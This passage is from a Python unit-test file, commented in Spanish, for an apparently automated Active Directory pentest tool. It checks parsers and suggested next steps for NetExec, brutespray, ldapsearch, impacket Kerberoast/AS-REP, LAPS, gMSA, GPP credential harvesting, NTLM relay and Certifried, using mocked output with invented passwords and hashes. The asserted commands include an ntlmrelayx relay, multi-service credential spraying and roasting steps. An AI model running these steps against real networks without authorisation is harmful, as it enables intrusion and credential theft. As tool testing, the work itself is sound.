    assert _mres3["_coerce"] is False and _mres3["_coerce_via"] == ""        # ni MS-RPRN/PAR ni MS-EFSR: sin coacción
    # BUG real (confirmado contra un host real): rpcdump SÍ corrió (rc=0) y confirmó el
    # negativo arriba — pedir repetirlo a mano es un "quick win" que ya está resuelto.
    assert not any("grep -iE" in n for n in _mres3["next"])
    # rpcdump NO instalado: sigue haciendo falta la sugerencia manual (es la única forma de
    # tener el dato) — distingue "ya lo sé y es que no" de "no lo sé".
    globals()["nxc_bin"], globals()["_rpcdump_bin"] = (lambda: None), (lambda: None)
    try:
        _mres4 = fp_msrpc("10.0.0.1", _msvc, _msvc, {}, False)
    finally:
        globals()["nxc_bin"], globals()["_rpcdump_bin"], globals()["run_capture"] = \
            _real_nxcbin_mc, _real_rpcdumpbin_mc, _real_rc_mc
    assert "impacket-rpcdump" in _mres4["missing"]
    assert any("grep -iE" in n for n in _mres4["next"])

    # _combine_relay_opportunity: combina _signing_disabled (smb) + _coerce (msrpc) del MISMO
    # host en un hallazgo 'critica' de relay reflexivo cuando los DOS aparecen — se llama en
    # run_one (tras los rellenos de placeholder DOMINIO/NETBIOS-DEL-DC), no dentro de
    # footprint_services, precisamente para que funcione igual tras --resume (ver su docstring).
    # SIEMPRE limpia la metadata interna, aparezca la combinación o no.
    _fs_smb = _fp("smb", "SMB / RPC", [445])
    _fs_smb["_signing_disabled"] = True
    _fs_rpc = _fp("msrpc", "MSRPC / WMI", [135])
    _fs_rpc["_coerce"], _fs_rpc["_coerce_via"] = True, "MS-EFSR"
    _combine_relay_opportunity([_fs_smb, _fs_rpc], "10.0.0.1")
    assert any(s == "critica" and "relay REFLEXIVO" in t and "MS-EFSR" in t for s, t in _fs_smb["findings"])
    assert any("ntlmrelayx.py -t smb://10.0.0.1" in n for n in _fs_smb["next"])
    assert "_signing_disabled" not in _fs_smb and "_coerce" not in _fs_rpc and "_coerce_via" not in _fs_rpc
    # Solo signing, sin coacción → ningún hallazgo nuevo (pero SÍ limpia la metadata).
    _fs_smb2 = _fp("smb", "SMB / RPC", [445]); _fs_smb2["_signing_disabled"] = True
    _fs_rpc2 = _fp("msrpc", "MSRPC / WMI", [135]); _fs_rpc2["_coerce"] = False
    _combine_relay_opportunity([_fs_smb2, _fs_rpc2], "10.0.0.1")
    assert not any("relay REFLEXIVO" in t for _s, t in _fs_smb2["findings"])
    assert "_signing_disabled" not in _fs_smb2 and "_coerce" not in _fs_rpc2
    # Sin footprint msrpc en absoluto (ni siquiera se detectó el puerto 135) → no debe petar.
    _fs_smb3 = _fp("smb", "SMB / RPC", [445]); _fs_smb3["_signing_disabled"] = True
    _combine_relay_opportunity([_fs_smb3], "10.0.0.1")
    assert not any("relay REFLEXIVO" in t for _s, t in _fs_smb3["findings"])
    assert "_signing_disabled" not in _fs_smb3

    # _suggest_brutespray: 0 o 1 servicio "crackeable" → None (hydra por protocolo ya alcanza,
    # no mete ruido). 2+ → UN footprint sintético con el recuento real y un '-H servicio://ip:
    # puerto' por cada puerto real (ver el docstring de la función: ya NO depende de ningún
    # .gnmap/.xml en disco ni del nombre de servicio que nmap le haya puesto al puerto).
    assert _suggest_brutespray([_fp("ssh", "SSH", [22])], "10.0.0.1") is None
    assert _suggest_brutespray([], "10.0.0.1") is None
    _bs_fps = [_fp("ssh", "SSH", [22]), _fp("ftp", "FTP", [21]), _fp("smb", "SMB / RPC", [445])]
    _bsres = _suggest_brutespray(_bs_fps, "10.0.0.1")
    assert _bsres is not None and _bsres["proto"] == "brutespray"
    assert any(s == "info" and "3 servicio" in t and "ssh" in t and "smbnt" in t for s, t in _bsres["findings"])
    _bs_cmd = _bsres["next"][0]
    assert "-H ssh://10.0.0.1:22" in _bs_cmd and "-H ftp://10.0.0.1:21" in _bs_cmd and "-H smbnt://10.0.0.1:445" in _bs_cmd, _bs_cmd
    assert "-f " not in _bs_cmd, _bs_cmd   # BUG real corregido: ya no depende de ningún fichero de nmap
    # Mismo bug, con las DOS firmas reales de un puerto SMB servido por Samba (139 Y 445, ambas
    # vistas en un run real) — '-H smbnt://...' sale para cada una, nunca se confunde con el
    # 'netbios-ssn' que nmap le pone de nombre de servicio (que es justo lo que rompía el '-f
    # deep.gnmap' de antes: brutespray no reconoce 'netbios-ssn', así que SMB se quedaba fuera
    # en silencio aunque el hallazgo dijera "crackeable").
    _bsres_samba = _suggest_brutespray([_fp("ssh", "SSH", [22]), _fp("smb", "SMB / RPC", [139, 445])], "10.0.0.1")
    _bs_cmd_samba = _bsres_samba["next"][0]
    assert "-H smbnt://10.0.0.1:139" in _bs_cmd_samba and "-H smbnt://10.0.0.1:445" in _bs_cmd_samba, _bs_cmd_samba
    # #59: imap_pop3 se discrimina por los PUERTOS reales, no asume ambos. 143-only → solo imap
    # (antes contaba imap Y pop3, inflando el conteo y listando un pop3 inexistente).
    _bsres_imap = _suggest_brutespray([_fp("ssh", "SSH", [22]), _fp("imap_pop3", "IMAP / POP3", [143])],
                                       "10.0.0.1")
    assert _bsres_imap is not None
    assert any("imap" in t and "pop3" not in t for s, t in _bsres_imap["findings"]), _bsres_imap["findings"]
    assert "-H imap://10.0.0.1:143" in _bsres_imap["next"][0] and "pop3://" not in _bsres_imap["next"][0]
    # con 143 Y 110 presentes, sí cuenta imap Y pop3
    _bsres_both = _suggest_brutespray([_fp("imap_pop3", "IMAP / POP3", [143, 110])], "10.0.0.1")
    assert _bsres_both is not None and any("imap" in t and "pop3" in t for s, t in _bsres_both["findings"])
    assert "-H imap://10.0.0.1:143" in _bsres_both["next"][0] and "-H pop3://10.0.0.1:110" in _bsres_both["next"][0]
    # #57: el modo spray MANTIENE '-p' (no lo sustituye). SNMP (UDP) va como cualquier otro: un
    # '-H snmp://ip:161' — ya no hace falta ningún aviso de udp.gnmap (#60 quedó obsoleto: ya no
    # se depende de qué fichero de nmap trae qué puerto).
    _bsres_sn = _suggest_brutespray([_fp("ssh", "SSH", [22]), _fp("snmp", "SNMP", [161])], "10.0.0.1")
    _bs_next_txt = " ".join(_bsres_sn["next"])
    assert "en vez de" not in _bs_next_txt and "MANTENIENDO" in _bs_next_txt, _bs_next_txt
    assert "-H snmp://10.0.0.1:161" in _bs_next_txt, _bs_next_txt
    # #63: mongodb cubierto por brutespray; oracle NO (no está en services.md de brutespray).
    assert "mongodb" in _BRUTESPRAY_EXTRA_PROTOS and "oracle" not in _BRUTESPRAY_EXTRA_PROTOS
    # #62: _brutespray_bulk no fuerza '-r 1' (usa el default 3 de brutespray) y no re-lanza en vacío.
    _real_bsbin62, _real_rc62, _bs_cmd62 = brutespray_bin, run_capture, {}
    def _cap_bs(cmd, timeout=None, **kw):
        _bs_cmd62["c"] = cmd
        return (0, "")
    globals()["brutespray_bin"], globals()["run_capture"] = (lambda: "FAKE_BS"), _cap_bs
    try:
        _brutespray_bulk(_fp("reuse-telnet", "x", [23]), "telnet", "1.2.3.4", 23, "telnet", [("u", "p")], None)
    finally:
        globals()["brutespray_bin"], globals()["run_capture"] = _real_bsbin62, _real_rc62
    assert "-r" not in _bs_cmd62["c"], _bs_cmd62["c"]
    # #29: _brutespray_is_v2 distingue la v2 (Go, con -no-tui/-summary) de la v1 (wrapper THC).
    assert _brutespray_is_v2("Usage of brutespray:\n  -no-tui\n  -summary\n  -checkpoint string") is True
    assert _brutespray_is_v2("brutespray.py Usage: -f <gnmapfile> -s ssh -t 5 --service") is False
    assert _brutespray_is_v2("") is True   # ante la duda, no bloquear
    # #31: un servicio crackeable SIN camino automatizado (oracle) se avisa aunque no haya nada que probar por nxc.
    _real_nxcbin31, _real_rc31 = nxc_bin, run_capture
    globals()["nxc_bin"], globals()["run_capture"] = (lambda: "FAKE_NXC"), (lambda *a, **kw: (1, "x"))
    try:
        _pc31 = provided_creds_check("1.2.3.4", [{"port": 1521, "name": "oracle-tns"}], [("scott", "tiger")])
    finally:
        globals()["nxc_bin"], globals()["run_capture"] = _real_nxcbin31, _real_rc31
    assert any("ORACLE" in t and "sin camino automatizado" in t
               for r in _pc31 for _s, t in r["findings"]), _pc31

    # _parse_maq / _maq_finding: 'MachineAccountQuota: N' de nxc -M maq (confirmado en su código
    # fuente). MAQ>0 → 'alta' (precondición de noPac/RBCD); MAQ=0 → 'info' (endurecido); sin dato → None.
    assert _parse_maq("MachineAccountQuota: 10") == 10
    assert _parse_maq("MachineAccountQuota: 0") == 0
    assert _parse_maq("") is None
    assert _parse_maq("sin el patrón") is None
    _maq10 = _maq_finding(10, prefix="AD")
    assert _maq10[0] == "alta" and "MachineAccountQuota = 10" in _maq10[1] and "noPac" in _maq10[1]
    _maq0 = _maq_finding(0, prefix="AD")
    assert _maq0[0] == "info" and "MachineAccountQuota = 0" in _maq0[1]
    assert _maq_finding(None) is None

    # _parse_nxc_tombstone / _tombstone_finding: objetos ELIMINADOS de AD vía 'nxc ldap -M tombstone'.
    # Fixtures con el formato real del módulo (claves rellenadas a 20 columnas, bloque por objeto,
    # 'Found N deleted objects'), montados a mano con datos inventados. Un objeto es una cuenta
    # (sAMAccountName) y el otro no (una OU: sAMAccountName vacío).
    _tomb_pfx = "TOMBSTONE   10.0.0.1        389    DC01             "
    _tomb_found = "\n".join([
        "LDAP        10.0.0.1        389    DC01             [+] corp.local\\svc_restore:Secret123",
        _tomb_pfx,
        _tomb_pfx + "sAMAccountName      : j.doe",
        _tomb_pfx + "description         : Soporte de segunda línea",
        _tomb_pfx + "dn                  : CN=John Doe\\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db,CN=Deleted Objects,DC=corp,DC=local",
        _tomb_pfx + "ID                  : 1c6b1deb-c372-4cbb-87b1-15031de169db",
        _tomb_pfx + "isDeleted           : TRUE",
        _tomb_pfx + "lastKnownParent     : OU=Soporte,DC=corp,DC=local",
        _tomb_pfx,
        _tomb_pfx + "sAMAccountName      :",
        _tomb_pfx + "description         :",
        _tomb_pfx + "dn                  : OU=Antiguos\\0ADEL:9f2c3a10-0000-4111-8222-333344445555,CN=Deleted Objects,DC=corp,DC=local",
        _tomb_pfx + "ID                  : 9f2c3a10-0000-4111-8222-333344445555",
        _tomb_pfx + "isDeleted           : TRUE",
        _tomb_pfx + "lastKnownParent     : DC=corp,DC=local",
        _tomb_pfx,
        _tomb_pfx + "Found 2 deleted objects",
    ])
    _tomb = _parse_nxc_tombstone(_tomb_found)
    assert _tomb["status"] == "found" and len(_tomb["objects"]) == 2, _tomb
    assert _tomb["objects"][0] == {
        "sam": "j.doe", "name": "John Doe", "description": "Soporte de segunda línea",
        "dn": "CN=John Doe\\0ADEL:1c6b1deb-c372-4cbb-87b1-15031de169db,CN=Deleted Objects,DC=corp,DC=local",
        "id": "1c6b1deb-c372-4cbb-87b1-15031de169db", "parent": "OU=Soporte,DC=corp,DC=local"}, _tomb["objects"][0]
    assert _tomb["objects"][1]["sam"] == "" and _tomb["objects"][1]["name"] == "Antiguos", _tomb["objects"][1]
    _tomb_empty = _tomb_pfx + "No objects are in a tombstone state"
    _tomb_hidden = _tomb_pfx + "Could not find the Deleted Objects container, AD recycle bin might not be active"
    assert _parse_nxc_tombstone(_tomb_empty) == {"status": "empty", "objects": []}
    assert _parse_nxc_tombstone(_tomb_hidden) == {"status": "hidden", "objects": []}
    assert _parse_nxc_tombstone("[-] Module not found: tombstone")["status"] == "nomodule"
    assert _parse_nxc_tombstone("")["status"] == "unknown" and _parse_nxc_tombstone(None)["status"] == "unknown"
    assert _parse_nxc_tombstone("LDAP 10.0.0.1 389 DC01 [-] corp.local\\u:p STATUS_LOGON_FAILURE")["status"] == "unknown"
    # Hay una cuenta → 'alta'; solo objetos que no son cuenta → 'media'; nada → None.
    _tomb_f = _tombstone_finding(_tomb["objects"], "svc_restore")
    assert _tomb_f[0] == "alta" and "2 objeto(s) ELIMINADO(S)" in _tomb_f[1] and "1 de ellos cuenta(s)" in _tomb_f[1], _tomb_f
    assert "j.doe (antes en OU=Soporte,DC=corp,DC=local; «Soporte de segunda línea»)" in _tomb_f[1], _tomb_f
    assert _tombstone_finding(_tomb["objects"][1:], "svc_restore")[0] == "media"
    assert _tombstone_finding([], "svc_restore") is None

    # _run_nxc_mods: un módulo que el nxc instalado no trae abortaba el LOTE ENTERO (argparse:
    # "invalid choice"); con la release v1.5.1 'enum_cve' tumbaba los 11 chequeos de postura y
    # 'mssql_cbt' los 4 de MSSQL. Ahora se quita el rechazado y se repite.
    _rm_calls = []

    def _fake_mods(cmd, timeout=None, quiet=False, **kw):
        _rm_calls.append(cmd)
        for bad in ("enum_cve", "otro_dev"):
            if bad in cmd:
                return 2, f"usage: nxc [-M MODULE]\nnxc: error: argument -M/--module: invalid choice: '{bad}' (choose from 'adcs', 'uac')"
        return 0, "SMB 10.0.0.1 445 DC01 [+] ok\nUAC 10.0.0.1 445 DC01 UAC Status: 1"
    _rm_res = _fp("smb", "x", [445])
    _rm_rc, _rm_out, _rm_missing = _run_nxc_mods(_rm_res, ["FAKE_NXC", "smb", "10.0.0.1"], ("uac", "enum_cve", "otro_dev", "spooler"), 30, runner=_fake_mods)
    assert _rm_missing == ["enum_cve", "otro_dev"] and _rm_rc == 0 and "UAC Status: 1" in _rm_out, (_rm_missing, _rm_out)
    assert len(_rm_calls) == 3 and _rm_calls[-1][3:] == ["-M", "uac", "-M", "spooler"], _rm_calls
    assert any("enum_cve" in st["cmd"] and st["ok"] is False and "NO se pudo hacer" in st["note"] for st in _rm_res["steps"]), _rm_res["steps"]
    _rm_res2 = _fp("smb", "x", [445])
    assert _run_nxc_mods(_rm_res2, ["FAKE_NXC", "smb", "10.0.0.1"], ("uac", "spooler"), 30, runner=_fake_mods)[2] == [] and not _rm_res2["steps"]

    # _parse_ldap_trusts: formato LDIF de ldapsearch (bloques separados por línea en blanco).
    # Un trust bidireccional forest-transitive (0x8|0x20=0x28=40) y otro entrante no-transitivo (0x1).
    _trust_ldif = (
        "dn: CN=otherforest.local,CN=System,DC=inlanefreight,DC=local\n"
        "trustPartner: otherforest.local\n"
        "trustDirection: 3\n"
        "trustType: 2\n"
        "trustAttributes: 40\n"
        "\n"
        "dn: CN=legacy.local,CN=System,DC=inlanefreight,DC=local\n"
        "trustPartner: legacy.local\n"
        "trustDirection: 1\n"
        "trustType: 1\n"
        "trustAttributes: 1\n")
    _trusts = _parse_ldap_trusts(_trust_ldif)
    assert len(_trusts) == 2
    assert _trusts[0] == {"partner": "otherforest.local", "direction": "bidireccional",
                          "type": "Active Directory", "forest_transitive": True, "within_forest": True,
                          "sid_filtering": False, "treat_as_external": False}
    assert _trusts[1] == {"partner": "legacy.local", "direction": "entrante",
                          "type": "Windows NT", "forest_transitive": False, "within_forest": False,
                          "sid_filtering": False, "treat_as_external": False}
    assert _parse_ldap_trusts("") == []
    assert _parse_ldap_trusts("sin trustPartner aquí") == []
    # #28: trustType 4 = DCE (MS-ADTS), antes se etiquetaba 'desconocido'.
    assert _parse_ldap_trusts("trustPartner: dce.local\ntrustDirection: 3\ntrustType: 4\ntrustAttributes: 0")[0]["type"] == "DCE"

    # fp_ldap: trusts anónimos vía ldapsearch (mismo base DN que namingContexts, sin llamada
    # de red extra de peso) — y MAQ anónimo (-M maq) cuando --users ya demostró lectura real.
    _real_have_ld, _real_rc_ld, _real_nxcbin_ld = globals()["have"], run_capture, nxc_bin
    globals()["have"] = lambda name: name in ("ldapsearch",)   # sin nxc: fuerza la rama ldapsearch
    globals()["nxc_bin"] = lambda: None

    def _fake_ld_rc(cmd, timeout=None, **kw):
        if cmd[0] == "ldapsearch" and "namingContexts" in cmd:
            return 0, "namingContexts: DC=inlanefreight,DC=local"
        if cmd[0] == "ldapsearch" and "(objectClass=trustedDomain)" in cmd:
            return 0, _trust_ldif
        return 0, ""
    globals()["run_capture"] = _fake_ld_rc
    try:
        _ldres = fp_ldap("10.0.0.1", [{"port": 389}], [{"port": 389, "name": "ldap", "scripts": {}}], {}, False)
    finally:
        globals()["have"], globals()["run_capture"], globals()["nxc_bin"] = _real_have_ld, _real_rc_ld, _real_nxcbin_ld
    assert any(s == "info" and "trust con 'otherforest.local'" in t and "TODO el bosque" in t for s, t in _ldres["findings"])
    assert any(s == "info" and "trust con 'legacy.local'" in t and "solo este dominio" in t for s, t in _ldres["findings"])

    # _creds_enum (ldap, autenticado): MAQ y trusts también con una credencial ya validada —
    # trusts por ldapsearch con bind simple (-D user@domain -y FICHERO, NUNCA la contraseña en
    # argv) ya que nxc no tiene '--trusts'; MAQ por 'nxc -M maq' como en el camino anónimo.
    _real_rc_ce, _real_certipy_ce, _real_have_ce = run_capture, globals().get("certipy_bin"), globals()["have"]
    globals()["certipy_bin"] = lambda: None   # sin certipy instalado: ese bloque se salta limpio
    globals()["have"] = lambda name: name in ("ldapsearch",)

    def _fake_ce_rc(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            assert "-D" in cmd and f"{cmd[cmd.index('-D') + 1]}" == "jon@inlanefreight.local"
            assert "-y" in cmd and "Welcome1" not in " ".join(cmd)   # el secreto NUNCA en argv (va por fichero)
            return 0, _trust_ldif
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 5"
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_rc
    _ceres = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local")
    finally:
        globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = _real_rc_ce, _real_certipy_ce, _real_have_ce
    assert any(s == "alta" and "MachineAccountQuota = 5" in t and "jon" in t for s, t in _ceres["findings"])
    assert any(s == "info" and "trust con 'otherforest.local'" in t and "cred jon" in t for s, t in _ceres["findings"])

    # _creds_enum(ldap, pool=...): un gMSA legible (--gmsa) es credencial de DOMINIO, reutilizable
    # contra cualquier host — debe entrar al pool de reutilización (a diferencia de LAPS, que es
    # local de UNA máquina concreta: solo se añade si el equipo de LAPS es ESTE MISMO objetivo —
    # ver el siguiente bloque de pruebas, más abajo).
    _real_rc_gmsa, _real_certipy_gmsa, _real_have_gmsa = run_capture, globals().get("certipy_bin"), globals()["have"]
    globals()["certipy_bin"] = lambda: None
    globals()["have"] = lambda name: False

    def _fake_gmsa_rc(cmd, timeout=None, quiet=False, **kw):
        if "--gmsa" in cmd:
            return 0, "LDAP 10.0.0.1 389 DC01 [*] Account:svc_app$  NTLM:aabbccddeeff00112233445566778899"
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_gmsa_rc
    _ceres_gmsa = _fp("reuse-ldap", "x", [389])
    _gmsa_pool = []
    try:
        _creds_enum(_ceres_gmsa, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local", pool=_gmsa_pool)
    finally:
        globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = _real_rc_gmsa, _real_certipy_gmsa, _real_have_gmsa
    assert any(c["user"] == "svc_app$" and c["is_hash"] and c["secret"] == "aabbccddeeff00112233445566778899"
               for c in _gmsa_pool), _gmsa_pool
    assert _ceres_gmsa.get("_cmd_for") is not None or True   # (no afecta _cmd_for; solo documenta que no revienta)
    # sin pool (None, valor por defecto): no revienta, simplemente no alimenta nada
    _ceres_gmsa_nopool = _fp("reuse-ldap", "x", [389])
    globals()["run_capture"] = _fake_gmsa_rc
    try:
        _creds_enum(_ceres_gmsa_nopool, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local")
    finally:
        globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = _real_rc_gmsa, _real_certipy_gmsa, _real_have_gmsa

    # TEMA 6/Priority 1: LAPS SÍ alimenta el pool, pero SOLO cuando el equipo de LAPS es ESTE
    # MISMO objetivo (dc_host) — el admin local de LAPS no vale contra otro equipo del dominio.
    _real_rc_laps, _real_certipy_laps, _real_have_laps = run_capture, globals().get("certipy_bin"), globals()["have"]
    globals()["certipy_bin"] = lambda: None
    globals()["have"] = lambda name: False

    def _fake_laps_rc(cmd, timeout=None, quiet=False, **kw):
        if "-M" in cmd and "laps" in cmd:
            return 0, ("LDAP 10.0.0.1 389 DC01 [*] Computer:DC01$ User:Administrator      Password:S3lfAdm1n!\n"
                       "LDAP 10.0.0.1 389 DC01 [*] Computer:WS02$ User:Administrator      Password:OtherBox!\n")
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_laps_rc
    _ceres_laps = _fp("reuse-ldap", "x", [389])
    _laps_pool = []
    try:
        _creds_enum(_ceres_laps, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local", dc_host="dc01.inlanefreight.local", pool=_laps_pool)
    finally:
        globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = _real_rc_laps, _real_certipy_laps, _real_have_laps
    # el equipo que coincide con dc_host (DC01) SÍ entra al pool; el OTRO equipo (WS02) no.
    assert _laps_pool == [{"user": "Administrator", "secret": "S3lfAdm1n!", "is_hash": False}], _laps_pool
    assert any(s == "critica" and "LAPS legible" in t and "DC01$" in t and "WS02$" in t
               for s, t in _ceres_laps["findings"]), _ceres_laps["findings"]   # el hallazgo sigue listando AMBOS equipos
    # sin dc_host (no se sabe si ESTE objetivo es alguno de los equipos listados): no se suelda nada.
    _ceres_laps_nodc = _fp("reuse-ldap", "x", [389])
    _laps_pool_nodc = []
    globals()["run_capture"] = _fake_laps_rc
    try:
        _creds_enum(_ceres_laps_nodc, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local", pool=_laps_pool_nodc)
    finally:
        globals()["run_capture"], globals()["certipy_bin"], globals()["have"] = _real_rc_laps, _real_certipy_laps, _real_have_laps
    assert _laps_pool_nodc == [], _laps_pool_nodc

    # _creds_enum(smb, pool=...): GPP autologon (Registry.xml) ya tenía parser estructurado
    # (_parse_gpp_autologin, usado en _dump_creds_batch1 tras Pwn3d!) pero esta 2ª vía (con
    # CUALQUIER credencial válida, no solo admin) solo miraba "Found credentials in" como texto
    # libre, sin alimentar el pool. Se reutiliza el MISMO parser aquí.
    _real_rc_gppsmb, _real_rcp_gppsmb = run_capture, globals().get("_run_capture_progressive")
    _real_certipy_gppsmb, _real_have_gppsmb = globals().get("certipy_bin"), globals()["have"]
    globals()["certipy_bin"] = lambda: None
    globals()["have"] = lambda name: False

    def _fake_gppsmb_rc(cmd, timeout=None, stall_timeout=None, quiet=False, **kw):
        if "-M" in cmd and "gpp_autologin" in cmd:
            return 0, ("SMB 10.0.0.1 445 WIN [*] Found credentials in Registry.xml\n"
                       "gpp_auto... 10.0.0.1 445 WIN Usernames: ['AdminLocal']\n"
                       "gpp_auto... 10.0.0.1 445 WIN Passwords: ['Winter2024!']")
        if "-M" in cmd and "gpp_password" in cmd:
            return 0, "SMB 10.0.0.1 445 WIN [*] no hallazgo"
        if "-M" in cmd and "nopac" in cmd:
            return 0, "SMB 10.0.0.1 445 WIN [*] ok"
        return 0, "SMB 10.0.0.1 445 WIN [*] ok"
    globals()["run_capture"] = _fake_gppsmb_rc
    globals()["_run_capture_progressive"] = _fake_gppsmb_rc
    _ceres_gppsmb = _fp("reuse-smb", "x", [445])
    _gppsmb_pool = []
    try:
        _creds_enum(_ceres_gppsmb, "FAKE_NXC", "smb", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   445, 445, None, domain="inlanefreight.local", pool=_gppsmb_pool)
    finally:
        globals()["run_capture"], globals()["_run_capture_progressive"] = _real_rc_gppsmb, _real_rcp_gppsmb
        globals()["certipy_bin"], globals()["have"] = _real_certipy_gppsmb, _real_have_gppsmb
    assert any(c["user"] == "AdminLocal" and c["secret"] == "Winter2024!" and not c["is_hash"]
               for c in _gppsmb_pool), _gppsmb_pool

    # _creds_enum (ldap, autenticado): --pso (FGPP) y -M obsolete — salidas REALES confirmadas
    # contra el código fuente de nxc (nxc/protocols/ldap.py método pso(); nxc/modules/obsolete.py).
    def _fake_ce_pso_obs(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, _trust_ldif
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 5"
        if "--pso" in cmd:
            return 0, ("LDAP 10.0.0.1 389 DC01 1 PSO Objects found!\n"
                       "LDAP 10.0.0.1 389 DC01 \n"
                       "LDAP 10.0.0.1 389 DC01 Policy Name: svc-accounts-pso\n"
                       "LDAP 10.0.0.1 389 DC01 Minimum Password Length: 4\n"
                       "LDAP 10.0.0.1 389 DC01 Complexity Enabled: FALSE")
        if "-M" in cmd and "obsolete" in cmd:
            return 0, ("LDAP 10.0.0.1 389 DC01 2 Obsolete hosts will be saved to /tmp/x.obsoletehosts.txt\n"
                       "LDAP 10.0.0.1 389 DC01 FILESRV01.inlanefreight.local (10.0.0.20) : Windows Server 2008 R2 Standard [pwd-last-set: 2019-02-01 10:00:00]\n"
                       "LDAP 10.0.0.1 389 DC01 OLDPC.inlanefreight.local (10.0.0.21) : Windows 7 Professional [pwd-last-set: 2020-05-12 08:30:00]")
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_pso_obs
    _ceres2 = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres2, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local")
    finally:
        globals()["run_capture"] = _real_rc_ce
    assert any(s == "media" and "1 política(s)" in t and "FGPP/PSO" in t for s, t in _ceres2["findings"]), _ceres2["findings"]
    assert any(s == "alta" and "2 equipo(s) con SO obsoleto" in t and "FILESRV01" in t and "OLDPC" in t
               for s, t in _ceres2["findings"]), _ceres2["findings"]

    # Sin PSOs ni hosts obsoletos → ningún hallazgo (ni falso positivo por "0 PSO Objects found").
    def _fake_ce_clean(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        if "--pso" in cmd:
            return 0, "LDAP 10.0.0.1 389 DC01 [*] Attempting to enumerate policies..."   # sin "N PSO Objects found"
        if "-M" in cmd and "obsolete" in cmd:
            return 0, "LDAP 10.0.0.1 389 DC01 No Obsolete Hosts Identified"
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_clean
    _ceres3 = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres3, "FAKE_NXC", "ldap", "10.0.0.1", "jon", "Welcome1", False, False, True,
                   389, 389, None, domain="inlanefreight.local")
    finally:
        globals()["run_capture"] = _real_rc_ce
    assert not any("PSO" in t or "SO obsoleto" in t for _s, t in _ceres3["findings"])

    # Clock skew (KRB_AP_ERR_SKEW): un Kerberoast/AS-REP CON credencial real que falla por reloj
    # desincronizado NO debe reportarse como "0 hashes/sin cuentas" — es indistinguible de un
    # negativo real sin esta detección. Caso real (HTB Fluffy): 1er intento "No entries found!"/
    # KRB_AP_ERR_SKEW con fluffy.htb/j.fleischman (credencial VÁLIDA); tras sincronizar el reloj
    # a mano, 3 hashes de verdad (operador: "ya que el as rep y el kerberoast lo debería de haber
    # hecho palantir").
    def _fake_ce_skew(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        if "-M" in cmd and "maq" in cmd:
            return 0, "MachineAccountQuota: 10"
        if cmd[0].startswith("GetUserSPNs") or cmd[0].startswith("GetNPUsers"):
            return 1, ("Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies\n\n"
                       "[-] CCache file is not found. Skipping...\n"
                       "[-] Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)")
        return 0, "LDAP 10.0.0.1 389 DC01 [*] ok"
    globals()["run_capture"] = _fake_ce_skew
    _ceres_skew = _fp("reuse-ldap", "x", [389])
    try:
        _creds_enum(_ceres_skew, "FAKE_NXC", "ldap", "10.0.0.1", "j.fleischman", "J0elTHEM4n1990!", False, False, True,
                   389, 389, None, domain="fluffy.htb")
    finally:
        globals()["run_capture"] = _real_rc_ce
    assert any(s == "media" and "Kerberoast" in t and "NO CONCLUYENTE" in t and "clock skew" in t
               for s, t in _ceres_skew["findings"]), _ceres_skew["findings"]
    assert any(s == "media" and "AS-REP roast" in t and "NO CONCLUYENTE" in t and "clock skew" in t
               for s, t in _ceres_skew["findings"]), _ceres_skew["findings"]
    assert not any("hash(es) de Kerberoast" in t or "hash(es) de AS-REP" in t for _s, t in _ceres_skew["findings"])
    assert any("sudo ntpdate 10.0.0.1 &&" in n and "GetUserSPNs" in n for n in _ceres_skew["next"]), _ceres_skew["next"]
    assert any("sudo ntpdate 10.0.0.1 &&" in n and "GetNPUsers" in n for n in _ceres_skew["next"]), _ceres_skew["next"]

    # Certifried (CVE-2022-26923): con MAQ>0 + una CA presente (aunque 'certipy find' NO marque
    # plantillas vulnerables) palantir sugiere el camino a DA que NO necesita plantilla vulnerable —
    # crear un equipo con dNSHostName = el del DC, pedir el cert de la plantilla 'Machine', autenticar
    # como el DC. Es condicional (solo DC sin el parche de may-2022) → next-step MANUAL etiquetado OPCIONAL.
    _real_rc_cf, _real_certipy_cf = run_capture, globals().get("certipy_bin")
    globals()["certipy_bin"] = lambda: "certipy"
    _CF_FIND = ("Certificate Authorities\n  0\n    CA Name                             : corp-DC-CA\n"
                "    DNS Name                            : dc01.corp.local\n"
                "Certificate Templates                   : [!] Could not find any vulnerable templates\n")
    def _fake_ce_certfried(cmd, timeout=None, quiet=False, **kw):
        if cmd[0] == "ldapsearch":
            return 0, ""
        if "-M" in cmd and "maq" in cmd:
